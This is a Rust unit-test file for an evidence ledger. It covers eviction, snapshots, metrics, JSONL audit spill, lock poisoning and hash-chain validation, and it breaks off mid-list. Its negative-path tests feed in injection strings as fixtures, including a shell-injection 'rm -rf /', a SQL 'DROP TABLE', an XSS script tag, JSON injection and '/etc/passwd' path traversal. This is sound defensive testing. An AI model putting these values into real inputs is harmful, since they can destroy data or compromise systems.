        assert_eq!(spill.snapshot().total_appended, 0);
    }

    // ── SharedEvidenceLedger ──

    #[test]
    fn shared_ledger_basic_operations() {
        let shared = SharedEvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        assert!(shared.is_empty());
        shared
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        assert_eq!(shared.len(), 1);
        assert!(!shared.is_empty());
    }

    #[test]
    fn shared_ledger_len_and_empty_track_retained_entries_without_snapshot() {
        let shared = SharedEvidenceLedger::new(LedgerCapacity::new(2, 100_000));
        assert_eq!(shared.len(), 0);
        assert!(shared.is_empty());

        shared
            .append(make_entry("DEC-001", 1))
            .expect("first append should succeed");
        shared
            .append(make_entry("DEC-002", 2))
            .expect("second append should succeed");
        shared
            .append(make_entry("DEC-003", 3))
            .expect("third append should evict oldest entry");

        assert_eq!(shared.len(), 2);
        assert!(!shared.is_empty());
        assert_eq!(shared.metrics().retained_entries, 2);
        assert_eq!(shared.snapshot().entries.len(), 2);
    }

    #[test]
    fn shared_ledger_snapshot() {
        let shared = SharedEvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        shared
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        shared
            .append(make_entry("DEC-002", 2))
            .expect("should succeed");
        let snap = shared.snapshot();
        assert_eq!(snap.entries.len(), 2);
    }

    #[test]
    fn shared_ledger_permits_parallel_read_guards() {
        let shared = SharedEvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        shared
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");

        let first_reader = shared.inner.read().expect("first read guard");
        let second_reader = shared
            .inner
            .try_read()
            .expect("second read guard should not block while first reader is active");

        assert_eq!(first_reader.len(), 1);
        assert_eq!(second_reader.metrics().retained_entries, 1);
    }

    #[test]
    fn shared_ledger_fails_closed_after_poisoned_lock() {
        let shared = SharedEvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        let poison_target = shared.clone();
        let join = std::thread::spawn(move || {
            let _guard = poison_target
                .inner
                .write()
                .expect("write lock acquired for poison test");
            assert!(false, "intentional poison");
        });
        assert!(join.join().is_err(), "poisoning thread should panic");

        assert!(
            shared.is_empty(),
            "poisoned shared ledger must stop serving retained entries"
        );
        assert!(
            matches!(
                shared.append(make_entry("DEC-001", 1)),
                Err(LedgerError::LockPoisoned)
            ),
            "poisoned shared ledger must stop accepting writes"
        );
        assert_eq!(shared.snapshot().entries.len(), 0);
        assert_eq!(shared.metrics().retained_entries, 0);
    }

    // ── Steady-state load ──

    #[test]
    fn steady_state_load_100_entries() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        for i in 1..=500u64 {
            ledger
                .append(make_entry(&format!("DEC-{i:05}"), i))
                .expect("should succeed");
        }
        assert_eq!(ledger.len(), 100);
        assert_eq!(ledger.total_appended(), 500);
        assert_eq!(ledger.total_evicted(), 400);
        assert!(ledger.current_bytes() <= 100_000);
    }

    // ── Edge cases ──

    #[test]
    fn capacity_one() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(1, 100_000));
        ledger
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        assert_eq!(ledger.len(), 1);
        ledger
            .append(make_entry("DEC-002", 2))
            .expect("should succeed");
        assert_eq!(ledger.len(), 1);
        assert_eq!(ledger.total_evicted(), 1);
        let entries: Vec<_> = ledger.iter_all().collect();
        assert_eq!(entries[0].1.decision_id, "DEC-002");
    }

    // ── DecisionKind labels ──

    #[test]
    fn decision_kind_labels() {
        assert_eq!(DecisionKind::Admit.label(), "admit");
        assert_eq!(DecisionKind::Deny.label(), "deny");
        assert_eq!(DecisionKind::Quarantine.label(), "quarantine");
        assert_eq!(DecisionKind::Release.label(), "release");
        assert_eq!(DecisionKind::Rollback.label(), "rollback");
        assert_eq!(DecisionKind::Throttle.label(), "throttle");
        assert_eq!(DecisionKind::Escalate.label(), "escalate");
    }

    // ── Spill determinism ──

    #[test]
    fn spill_determinism_two_runs_identical() {
        fn run_spill() -> String {
            let dir = tempfile::tempdir().expect("should succeed");
            let path = dir.path().join("spill.jsonl");
            {
                let mut spill = LabSpillMode::with_file(LedgerCapacity::new(100, 100_000), &path)
                    .expect("should succeed");
                for i in 1..=3 {
                    spill
                        .append(make_entry(&format!("DEC-{i:03}"), i))
                        .expect("should succeed");
                }
            }
            std::fs::read_to_string(&path).expect("should succeed")
        }
        let run1 = run_spill();
        let run2 = run_spill();
        assert_eq!(run1, run2, "spill output must be deterministic");
    }

    // ── Additional named tests for verification script ──

    #[test]
    fn append_assigns_monotonic_ids() {
        // Alias for entry_ids_are_monotonic (verification script checks this name)
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        let id1 = ledger
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        let id2 = ledger
            .append(make_entry("DEC-002", 2))
            .expect("should succeed");
        assert!(id1 < id2);
    }

    #[test]
    fn eviction_at_max_entries() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(2, 100_000));
        ledger
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        ledger
            .append(make_entry("DEC-002", 2))
            .expect("should succeed");
        ledger
            .append(make_entry("DEC-003", 3))
            .expect("should succeed");
        assert_eq!(ledger.len(), 2);
        assert_eq!(ledger.total_evicted(), 1);
    }

    #[test]
    fn fifo_order_maintained_across_many_evictions() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(3, 100_000));
        for i in 1..=20u64 {
            ledger
                .append(make_entry(&format!("DEC-{i:03}"), i))
                .expect("should succeed");
        }
        assert_eq!(ledger.len(), 3);
        let entries: Vec<_> = ledger.iter_all().collect();
        assert_eq!(entries[0].1.decision_id, "DEC-018");
        assert_eq!(entries[1].1.decision_id, "DEC-019");
        assert_eq!(entries[2].1.decision_id, "DEC-020");
    }

    #[test]
    fn eviction_at_max_bytes() {
        let entry = make_entry("DEC-X", 1);
        let sz = entry.estimated_size();
        let max_bytes = sz * 2 + 5;
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, max_bytes));
        ledger
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        ledger
            .append(make_entry("DEC-002", 2))
            .expect("should succeed");
        ledger
            .append(make_entry("DEC-003", 3))
            .expect("should succeed");
        assert!(ledger.current_bytes() <= max_bytes);
        assert!(ledger.total_evicted() > 0);
    }

    #[test]
    fn entry_too_large_rejected() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 50));
        let result = ledger.append(make_entry_with_payload("DEC-BIG", 1, 500));
        assert!(matches!(result, Err(LedgerError::EntryTooLarge { .. })));
    }

    #[test]
    fn iter_recent_empty_ledger() {
        let ledger = EvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        assert_eq!(ledger.iter_recent(10).count(), 0);
    }

    #[test]
    fn snapshot_reflects_current_state() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        ledger
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        ledger
            .append(make_entry("DEC-002", 2))
            .expect("should succeed");
        let snap = ledger.snapshot();
        assert_eq!(snap.entries.len(), 2);
        assert_eq!(snap.total_appended, 2);
    }

    #[test]
    fn snapshot_is_independent_of_ledger() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        ledger
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        let snap = ledger.snapshot();
        ledger
            .append(make_entry("DEC-002", 2))
            .expect("should succeed");
        assert_eq!(snap.entries.len(), 1); // snap unchanged
        assert_eq!(ledger.len(), 2);
    }

    #[test]
    fn deterministic_identical_inputs_produce_identical_snapshots() {
        fn run() -> LedgerSnapshot {
            let mut l = EvidenceLedger::new(LedgerCapacity::new(5, 100_000));
            for i in 1..=8 {
                l.append(make_entry(&format!("DEC-{i:03}"), i))
                    .expect("should succeed");
            }
            l.snapshot()
        }
        let s1 = run();
        let s2 = run();
        assert_eq!(s1.entries.len(), s2.entries.len());
        assert_eq!(s1.total_appended, s2.total_appended);
    }

    #[test]
    fn two_ledgers_same_input_same_snapshot() {
        let mut l1 = EvidenceLedger::new(LedgerCapacity::new(3, 100_000));
        let mut l2 = EvidenceLedger::new(LedgerCapacity::new(3, 100_000));
        for i in 1..=5u64 {
            l1.append(make_entry(&format!("DEC-{i:03}"), i))
                .expect("should succeed");
            l2.append(make_entry(&format!("DEC-{i:03}"), i))
                .expect("should succeed");
        }
        let s1 = l1.snapshot();
        let s2 = l2.snapshot();
        assert_eq!(s1.entries.len(), s2.entries.len());
        for (a, b) in s1.entries.iter().zip(s2.entries.iter()) {
            assert_eq!(a.0, b.0);
            assert_eq!(a.1.decision_id, b.1.decision_id);
        }
    }

    #[test]
    fn evidence_ledger_is_send_sync() {
        fn assert_send_sync<T: Send + Sync>() {}
        assert_send_sync::<SharedEvidenceLedger>();
    }

    #[test]
    fn full_lifecycle_append_evict_snapshot_iterate() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(3, 100_000));
        for i in 1..=6u64 {
            ledger
                .append(make_entry(&format!("DEC-{i:03}"), i))
                .expect("should succeed");
        }
        assert_eq!(ledger.len(), 3);
        assert_eq!(ledger.total_evicted(), 3);
        let snap = ledger.snapshot();
        assert_eq!(snap.entries.len(), 3);
        let recent: Vec<_> = ledger.iter_recent(2).collect();
        assert_eq!(recent.len(), 2);
    }

    #[test]
    fn single_capacity_ledger() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(1, 100_000));
        for i in 1..=10u64 {
            ledger
                .append(make_entry(&format!("DEC-{i:03}"), i))
                .expect("should succeed");
        }
        assert_eq!(ledger.len(), 1);
        assert_eq!(ledger.total_evicted(), 9);
    }

    #[test]
    fn variable_size_entries_respect_max_bytes() {
        let small = make_entry("DEC-S", 1);
        let sz = small.estimated_size();
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, sz * 3));
        for i in 1..=10u64 {
            ledger
                .append(make_entry(&format!("DEC-{i:03}"), i))
                .expect("should succeed");
        }
        assert!(ledger.current_bytes() <= sz * 3);
    }

    mod ledger_observability_contract_tests {
        use super::*;

        #[test]
        fn metrics_emission_matches_snapshot_and_live_accessors() {
            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(2, 100_000));
            for i in 1..=3u64 {
                ledger
                    .append(make_entry(&format!("DEC-{i:03}"), i))
                    .expect("append should succeed");
            }

            let metrics = ledger.metrics();
            let snapshot = ledger.snapshot();

            assert_eq!(metrics.retained_entries, ledger.len());
            assert_eq!(metrics.retained_entries, snapshot.entries.len());
            assert_eq!(metrics.total_appended, ledger.total_appended());
            assert_eq!(metrics.total_appended, snapshot.total_appended);
            assert_eq!(metrics.total_evicted, ledger.total_evicted());
            assert_eq!(metrics.total_evicted, snapshot.total_evicted);
            assert_eq!(metrics.current_bytes, ledger.current_bytes());
            assert_eq!(metrics.current_bytes, snapshot.current_bytes);
            assert_eq!(metrics.max_entries, 2);
            assert_eq!(metrics.max_bytes, 100_000);
        }

        #[test]
        fn metrics_emission_is_unchanged_by_rejected_append() {
            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(2, 200));
            let before = ledger.metrics();

            let result = ledger.append(make_entry_with_payload("DEC-BIG", 9, 10_000));

            assert!(matches!(result, Err(LedgerError::EntryTooLarge { .. })));
            assert_eq!(ledger.metrics(), before);
            assert!(ledger.is_empty());
        }

        #[test]
        fn metrics_emission_is_unchanged_by_zero_capacity_rejection() {
            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(0, 100_000));
            let before = ledger.metrics();

            let result = ledger.append(make_entry("DEC-ZERO-METRICS", 1));

            assert!(matches!(result, Err(LedgerError::ZeroEntryCapacity)));
            assert_eq!(ledger.metrics(), before);
            assert!(ledger.snapshot().entries.is_empty());
        }

        #[test]
        fn structured_append_and_eviction_event_format_is_stable() {
            let entry = make_entry("DEC-STRUCT", 7);

            assert_eq!(
                format!("{}", format_ledger_append_event(EntryId(7), &entry, 123)),
                "EVD-LEDGER-001: entry=E-00000007, decision=DEC-STRUCT, epoch=7, size=123"
            );
            assert_eq!(
                format!("{}", format_ledger_eviction_event(EntryId(8), &entry, 456)),
                "EVD-LEDGER-002: evicted entry_id=E-00000008, decision=DEC-STRUCT, epoch=7, freed_bytes=456"
            );
        }

        #[test]
        fn structured_capacity_spill_and_lock_event_format_is_stable() {
            let capacity = LedgerCapacity::new(3, 4096);
            let entry = make_entry("DEC-CAP", 11);

            assert_eq!(
                format!("{}", format_ledger_init_event(&capacity)),
                "EVD-LEDGER-004: evidence ledger initialized: max_entries=3, max_bytes=4096"
            );
            assert_eq!(
                format!("{}", format_ledger_zero_capacity_event(&entry)),
                "EVD-LEDGER-004: append rejected because max_entries=0, epoch=11"
            );
            assert_eq!(
                format!(
                    "{}",
                    format_ledger_entry_too_large_event(5000, 4096, entry.epoch_id)
                ),
                "EVD-LEDGER-004: entry size 5000 exceeds max_bytes 4096, epoch=11"
            );
            assert_eq!(
                format!("{}", format_ledger_spill_event(EntryId(12), 99)),
                "EVD-LEDGER-003: spill wrote entry=E-00000012, bytes=99"
            );
            assert_eq!(
                format_ledger_lock_poison_fail_closed_event(),
                "EVD-LEDGER-005: evidence ledger lock poisoned; refusing shared access"
            );
        }

        #[test]
        fn audit_log_spill_emits_valid_jsonl_in_append_order() {
            let (writer, buffer) = SharedBufferWriter::new();
            let mut spill = LabSpillMode::new(LedgerCapacity::new(10, 100_000), Box::new(writer));

            for i in 1..=3u64 {
                spill
                    .append(make_entry(&format!("DEC-{i:03}"), i))
                    .expect("spill append should succeed");
            }

            let parsed = parsed_spill_entries(&buffer);
            let ids: Vec<_> = parsed
                .iter()
                .map(|entry| entry.decision_id.as_str())
                .collect();

            assert_eq!(ids, vec!["DEC-001", "DEC-002", "DEC-003"]);
            assert!(parsed.iter().all(|entry| entry.schema_version == "1.0"));
            assert_eq!(spill.metrics().total_appended, 3);
        }

        #[test]
        fn audit_log_spill_matches_finalized_snapshot_entries() {
            let (writer, buffer) = SharedBufferWriter::new();
            let mut spill = LabSpillMode::new(LedgerCapacity::new(10, 100_000), Box::new(writer));

            for i in 1..=3u64 {
                spill
                    .append(make_entry(&format!("DEC-{i:03}"), i))
                    .expect("spill append should succeed");
            }

            let parsed = parsed_spill_entries(&buffer);
            let snapshot_entries: Vec<_> = spill
                .snapshot()
                .entries
                .into_iter()
                .map(|(_, entry)| entry)
                .collect();

            assert_eq!(
                parsed, snapshot_entries,
                "spill JSONL must match the finalized in-memory entries"
            );
        }

        #[test]
        fn audit_log_preserves_full_history_after_memory_eviction() {
            let (writer, buffer) = SharedBufferWriter::new();
            let mut spill = LabSpillMode::new(LedgerCapacity::new(2, 100_000), Box::new(writer));

            for i in 1..=4u64 {
                spill
                    .append(make_entry(&format!("DEC-{i:03}"), i))
                    .expect("spill append should succeed");
            }

            let parsed = parsed_spill_entries(&buffer);
            let audit_ids: Vec<_> = parsed
                .iter()
                .map(|entry| entry.decision_id.as_str())
                .collect();
            let retained_ids = snapshot_decision_ids(&spill.snapshot());

            assert_eq!(audit_ids, vec!["DEC-001", "DEC-002", "DEC-003", "DEC-004"]);
            assert_eq!(retained_ids, vec!["DEC-003", "DEC-004"]);
            assert_eq!(spill.metrics().total_appended, 4);
            assert_eq!(spill.metrics().total_evicted, 2);
        }

        #[test]
        fn audit_log_rejected_entry_does_not_write_partial_line() {
            let (writer, buffer) = SharedBufferWriter::new();
            let mut spill = LabSpillMode::new(LedgerCapacity::new(10, 1_000), Box::new(writer));
            spill
                .append(make_entry("DEC-OK", 1))
                .expect("initial spill append should succeed");
            let before = captured_text(&buffer);

            let result = spill.append(make_entry_with_payload("DEC-BIG", 2, 10_000));

            assert!(matches!(result, Err(LedgerError::EntryTooLarge { .. })));
            assert_eq!(captured_text(&buffer), before);
            assert_eq!(parsed_spill_entries(&buffer).len(), 1);
            assert_eq!(spill.metrics().total_appended, 1);
        }

        #[test]
        fn audit_log_zero_capacity_rejection_does_not_write_line() {
            let (writer, buffer) = SharedBufferWriter::new();
            let mut spill = LabSpillMode::new(LedgerCapacity::new(0, 100_000), Box::new(writer));

            let result = spill.append(make_entry("DEC-ZERO", 1));

            assert!(matches!(result, Err(LedgerError::ZeroEntryCapacity)));
            assert!(captured_text(&buffer).is_empty());
            assert_eq!(spill.metrics().total_appended, 0);
            assert_eq!(spill.metrics().retained_entries, 0);
        }

        #[test]
        fn shared_zero_capacity_rejection_leaves_metrics_empty() {
            let shared = SharedEvidenceLedger::new(LedgerCapacity::new(0, 100_000));

            let result = shared.append(make_entry("DEC-SHARED-ZERO", 1));

            assert!(matches!(result, Err(LedgerError::ZeroEntryCapacity)));
            assert_eq!(shared.metrics().retained_entries, 0);
            assert_eq!(shared.metrics().total_appended, 0);
            assert_eq!(shared.snapshot().entries.len(), 0);
        }

        #[test]
        fn negative_unicode_injection_in_decision_ids() {
            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 1_000_000));

            let malicious_ids = vec![
                "normal\u{202e}evil\u{202c}decision", // BiDi override
                "decision\u{200b}\u{feff}hidden",     // Zero-width chars
                "decision\nnewline",                  // Newline injection
                "decision\ttab",                      // Tab injection
                "decision\x00null",                   // Null byte
                "../../../etc/passwd",                // Path traversal
                "decision\"quote",                    // Quote injection
            ];

            // bd-o776s: prod now fail-closes on C0 control characters in text fields
            // (NUL, LF, CR, ESC, …) as a log-injection defense (validate_text_field); tab
            // and space are exempt and every other byte is stored opaquely. Malicious IDs are
            // therefore handled safely either way — control-char IDs are rejected cleanly,
            // the rest are preserved verbatim for forensics.
            let mut stored_ids = Vec::new();
            for (i, malicious_id) in malicious_ids.iter().enumerate() {
                let mut entry = make_entry("BASE", i as u64);
                entry.decision_id = malicious_id.to_string();

                let has_control = malicious_id
                    .bytes()
                    .any(|b| b < 32 && b != b' ' && b != b'\t');
                let result = ledger.append(entry);
                if has_control {
                    assert!(
                        matches!(result, Err(LedgerError::InvalidControlCharacters { .. })),
                        "control-char decision_id should be rejected: {result:?}"
                    );
                } else {
                    assert!(
                        result.is_ok(),
                        "opaque malicious id should append: {result:?}"
                    );
                    stored_ids.push((*malicious_id).to_string());
                }
            }

            let snapshot = ledger.snapshot();
            assert_eq!(snapshot.entries.len(), stored_ids.len());

            for ((_, entry), expected_id) in snapshot.entries.iter().zip(&stored_ids) {
                assert_eq!(entry.decision_id, *expected_id);
            }
        }

        #[test]
        fn negative_massive_payload_memory_exhaustion() {
            use base64::Engine as _;
            use base64::engine::general_purpose::STANDARD as BASE64_STANDARD;

            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(10, 100_000_000));

            // Create massive JSON payloads (10MB each)
            let massive_array: Vec<u8> = vec![0x42; 10_000_000];
            let massive_payload = serde_json::json!({
                "massive_data": BASE64_STANDARD.encode(&massive_array),
                "description": "memory exhaustion test"
            });

            for i in 0..5 {
                let mut entry = make_entry(&format!("MASSIVE-{}", i), i);
                entry.payload = massive_payload.clone();

                let result = ledger.append(entry);
                // Should handle large payloads gracefully
                if result.is_err() {
                    // Acceptable if it rejects due to size limits
                    continue;
                }
            }

            // Ledger should remain functional
            let final_entry = make_entry("FINAL", 999);
            let result = ledger.append(final_entry);
            assert!(result.is_ok());
        }

        #[test]
        fn negative_timestamp_arithmetic_overflow_boundaries() {
            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(50, 1_000_000));

            let overflow_timestamps = vec![
                u64::MAX,
                u64::MAX - 1,
                u64::MAX / 2,
                (1u64 << 63) - 1,
                0, // Epoch start
            ];

            for (i, timestamp) in overflow_timestamps.iter().enumerate() {
                let mut entry = make_entry(&format!("OVERFLOW-{}", i), i as u64);
                entry.timestamp_ms = *timestamp;

                let result = ledger.append(entry);
                assert!(result.is_ok());
            }

            let snapshot = ledger.snapshot();
            assert_eq!(snapshot.entries.len(), overflow_timestamps.len());

            for ((_, entry), expected_ts) in snapshot.entries.iter().zip(&overflow_timestamps) {
                assert_eq!(entry.timestamp_ms, *expected_ts);
            }
        }

        #[test]
        fn negative_epoch_id_boundary_conditions() {
            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(20, 500_000));

            let boundary_epochs = vec![0, 1, u64::MAX, u64::MAX - 1, u64::MAX / 2];

            for (i, epoch) in boundary_epochs.iter().enumerate() {
                let mut entry = make_entry(&format!("EPOCH-{}", i), i as u64);
                entry.epoch_id = *epoch;

                let result = ledger.append(entry);
                assert!(result.is_ok());
            }

            let snapshot = ledger.snapshot();
            for ((_, entry), expected_epoch) in snapshot.entries.iter().zip(&boundary_epochs) {
                assert_eq!(entry.epoch_id, *expected_epoch);
            }
        }

        #[test]
        fn negative_malformed_json_payload_resilience() {
            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(30, 1_000_000));

            // Create entries with various malformed payload structures
            let malformed_payloads = vec![
                serde_json::json!(null),
                serde_json::json!("not an object"),
                serde_json::json!(["array", "instead", "of", "object"]),
                serde_json::json!(42),
                serde_json::json!(true),
                serde_json::Value::String("\u{FFFF}invalid\u{0000}chars".to_string()),
            ];

            for (i, payload) in malformed_payloads.iter().enumerate() {
                let mut entry = make_entry(&format!("MALFORMED-{}", i), i as u64);
                entry.payload = payload.clone();

                let result = ledger.append(entry);
                assert!(result.is_ok());
            }

            // Verify all entries were stored correctly
            let snapshot = ledger.snapshot();
            assert_eq!(snapshot.entries.len(), malformed_payloads.len());
        }

        #[test]
        fn negative_capacity_overflow_fifo_behavior_stress() {
            // bd-o776s: this exercises ENTRY-count FIFO (max_entries=3). Each chained, signed
            // entry now serializes larger (128-hex signature + 64-hex prev_entry_hash framing),
            // so the old 1000-byte secondary budget evicted down to 2 before the entry cap
            // bound. Make the entry-count cap the binding constraint with a generous byte cap.
            let small_capacity = LedgerCapacity::new(3, 1_000_000);
            let mut ledger = EvidenceLedger::new(small_capacity);

            // Add many entries to force overflow
            for i in 0..100 {
                let entry = make_entry(&format!("STRESS-{:04}", i), i);
                let result = ledger.append(entry);
                assert!(result.is_ok());
            }

            let snapshot = ledger.snapshot();
            assert_eq!(snapshot.entries.len(), 3);

            // Should retain the last 3 entries (97, 98, 99)
            let retained_ids: Vec<String> = snapshot
                .entries
                .iter()
                .map(|(_, e)| e.decision_id.clone())
                .collect();

            assert_eq!(
                retained_ids,
                vec!["STRESS-0097", "STRESS-0098", "STRESS-0099"]
            );
        }

        #[test]
        fn negative_concurrent_append_thread_safety() {
            use std::sync::Arc;
            use std::thread;

            let shared_ledger = Arc::new(SharedEvidenceLedger::new(LedgerCapacity::new(
                1000, 10_000_000,
            )));

            let mut handles = Vec::new();

            for thread_id in 0..4 {
                let ledger = Arc::clone(&shared_ledger);
                let handle = thread::spawn(move || {
                    for i in 0..250 {
                        let entry = make_entry(
                            &format!("T{}-{:03}", thread_id, i),
                            (thread_id * 1000 + i) as u64,
                        );
                        let _ = ledger.append(entry);
                    }
                });
                handles.push(handle);
            }

            for handle in handles {
                handle.join().expect("Thread should complete");
            }

            // All 1000 entries should be present
            let snapshot = shared_ledger.snapshot();
            assert_eq!(snapshot.entries.len(), 1000);

            let metrics = shared_ledger.metrics();
            assert_eq!(metrics.total_appended, 1000);
            assert_eq!(metrics.retained_entries, 1000);
        }

        #[test]
        fn negative_size_bytes_calculation_edge_cases() {
            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 1000));

            // Test with manual size_bytes that don't match actual size
            let mut entry = make_entry("SIZE-TEST", 1);
            entry.size_bytes = usize::MAX; // Impossible size

            let result = ledger.append(entry);
            if result.is_err() {
                // Should reject if size validation is strict
                return;
            }

            // Test with zero size_bytes
            let mut zero_size_entry = make_entry("ZERO-SIZE", 2);
            zero_size_entry.size_bytes = 0;

            let result = ledger.append(zero_size_entry);
            assert!(result.is_ok());

            let snapshot = ledger.snapshot();
            assert!(snapshot.entries.len() <= 2);
        }

        #[test]
        fn negative_empty_string_field_edge_cases() {
            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(50, 500_000));

            let empty_field_entries = vec![
                EvidenceEntry {
                    schema_version: "".to_string(),
                    entry_id: Some("".to_string()),
                    decision_id: "".to_string(),
                    decision_kind: DecisionKind::Admit,
                    decision_time: "".to_string(),
                    timestamp_ms: 0,
                    trace_id: "".to_string(),
                    epoch_id: 0,
                    payload: serde_json::json!({}),
                    size_bytes: 0,
                    signature: String::new(),
                    prev_entry_hash: String::new(),
                },
                EvidenceEntry {
                    schema_version: "v1.0".to_string(),
                    entry_id: None, // None variant
                    decision_id: "valid-id".to_string(),
                    decision_kind: DecisionKind::Deny,
                    decision_time: "2024-01-01T00:00:00Z".to_string(),
                    timestamp_ms: 1700000000000,
                    trace_id: "trace-123".to_string(),
                    epoch_id: 1,
                    payload: serde_json::json!({"empty": {}}),
                    size_bytes: 100,
                    signature: String::new(),
                    prev_entry_hash: String::new(),
                },
            ];

            for entry in empty_field_entries {
                let result = ledger.append(entry);
                assert!(result.is_ok());
            }

            let snapshot = ledger.snapshot();
            assert_eq!(snapshot.entries.len(), 2);
        }

        #[test]
        fn test_append_validation_optimized_byte_identical() {
            // Test that optimized append validation produces identical results
            // to the original hex string approach
            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 1_000_000));

            // Append first entry to establish hash chain
            let first_entry = test_entry("first-decision", 1);
            let result1 = ledger.append(first_entry);
            assert!(result1.is_ok());

            // Get the hash of the first entry for the second entry's prev_hash
            let snapshot = ledger.snapshot();
            let first_hash = evidence_entry_hash_hex(&snapshot.entries[0].1);

            // Create second entry with correct prev_entry_hash
            let mut second_entry = test_entry("second-decision", 2);
            second_entry.prev_entry_hash = first_hash.clone();

            // Append should succeed with correct hash chain
            let result2 = ledger.append(second_entry.clone());
            assert!(result2.is_ok(), "Append with correct hash should succeed");

            // bd-o776s: after the second append the chain head advanced to the second entry's
            // hash, so a mis-chained third entry must be rejected against THAT head — not the
            // first entry's hash. (The prior assertion pinned `first_hash` and never ran.)
            let head_after_second =
                evidence_entry_hash_hex(&ledger.snapshot().entries.last().expect("entry").1);

            // Create third entry with wrong prev_entry_hash to test error case
            let mut third_entry = test_entry("third-decision", 3);
            third_entry.prev_entry_hash =
                "0000000000000000000000000000000000000000000000000000000000000000".to_string();

            // Append should fail with incorrect hash chain
            let result3 = ledger.append(third_entry);
            assert!(result3.is_err(), "Append with incorrect hash should fail");

            match result3.unwrap_err() {
                LedgerError::HashChainBroken {
                    expected_hash,
                    provided_hash,
                } => {
                    // Verify error reports the current chain head as the expected hash
                    assert_eq!(expected_hash, head_after_second);
                    assert_eq!(
                        provided_hash,
                        "0000000000000000000000000000000000000000000000000000000000000000"
                    );
                }
                other => panic!("Expected HashChainBroken error, got: {:?}", other),
            }
        }

        // ── NEGATIVE-PATH TESTS: Security & Robustness ──────────────────

        #[test]
        fn test_negative_decision_id_with_unicode_injection_attacks() {
            use crate::security::constant_time;

            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 1_000_000));

            let malicious_decision_ids: Vec<String> = vec![
                "decision\u{202E}fake\u{202C}".to_string(), // BiDi override attack
                "decision\x1b[31mred\x1b[0m".to_string(),   // ANSI escape injection
                "decision\0null\r\n\t".to_string(),         // Control character injection
                "decision\"}{\"admin\":true,\"bypass".to_string(), // JSON injection attempt
                "decision/../../etc/passwd".to_string(),    // Path traversal attempt
                "decision\u{FEFF}BOM".to_string(),          // Byte order mark
                "decision\u{200B}\u{200C}\u{200D}".to_string(), // Zero-width characters
                "decision<script>alert(1)</script>".to_string(), // XSS attempt
                "decision'; DROP TABLE evidence; --".to_string(), // SQL injection attempt
                "decision||rm -rf /".to_string(),           // Shell injection attempt
                "x".repeat(100_000),                        // Extremely long decision ID (100KB)
            ];

            for malicious_id in malicious_decision_ids {
                let malicious_entry = EvidenceEntry {
                    schema_version: "test-v1".to_string(),
                    entry_id: None,
                    decision_id: malicious_id.to_string(),
                    decision_kind: DecisionKind::Admit,
                    decision_time: "2026-04-17T10:00:00Z".to_string(),
                    timestamp_ms: 1234567890000,
                    trace_id: "test-trace".to_string(),
                    epoch_id: 1,
                    payload: serde_json::json!({"test": "data"}),
                    size_bytes: 0,
                    signature: String::new(),
                    prev_entry_hash: String::new(),
                };

                // Test ledger append with malicious decision ID.
                // bd-o776s: prod fail-closes on C0 control characters (ESC, NUL, CR, LF) as a
                // log-injection defense; everything else is stored opaquely. Both outcomes are
                // safe handling of the malicious input.
                let has_control = malicious_id
                    .bytes()
                    .any(|b| b < 32 && b != b' ' && b != b'\t');
                let result = ledger.append(malicious_entry.clone());
                if has_control {
                    assert!(
                        matches!(result, Err(LedgerError::InvalidControlCharacters { .. })),
                        "control-char decision_id should be rejected: {result:?}"
                    );
                } else {
                    assert!(
                        result.is_ok(),
                        "ledger should handle malicious decision IDs"
                    );
                }

                if let Ok(entry_id) = result {
                    // Verify entry is stored with decision ID preserved
                    let snapshot = ledger.snapshot();
                    let stored_entry = snapshot
                        .entries
                        .iter()
                        .find(|e| e.1.entry_id == Some(entry_id.to_string()))
                        .map(|(_, entry)| entry);

                    if let Some(entry) = stored_entry {
                        assert_eq!(
                            entry.decision_id, malicious_id,
                            "decision ID should be preserved for forensics"
                        );
                    }
                }

                // Test JSON serialization safety
                let json =
                    serde_json::to_string(&malicious_entry).expect("serialization should work");
                let parsed: serde_json::Value =
                    serde_json::from_str(&json).expect("JSON should be valid");

                // Verify no injection occurred in JSON structure
                assert!(
                    parsed.get("admin").is_none(),
                    "JSON injection should not create admin field"
                );
                assert!(
                    parsed.get("bypass").is_none(),
                    "JSON injection should not create bypass field"
                );

                // Test constant-time comparison for decision IDs
                let normal_id = "normal-decision-123";
                assert!(
                    !constant_time::ct_eq(&malicious_id, normal_id),
                    "decision ID comparison should be constant-time"
                );
            }

            // Test with decision IDs that might bypass audit trails
            let audit_bypass_ids = [
                "",                       // Empty decision ID
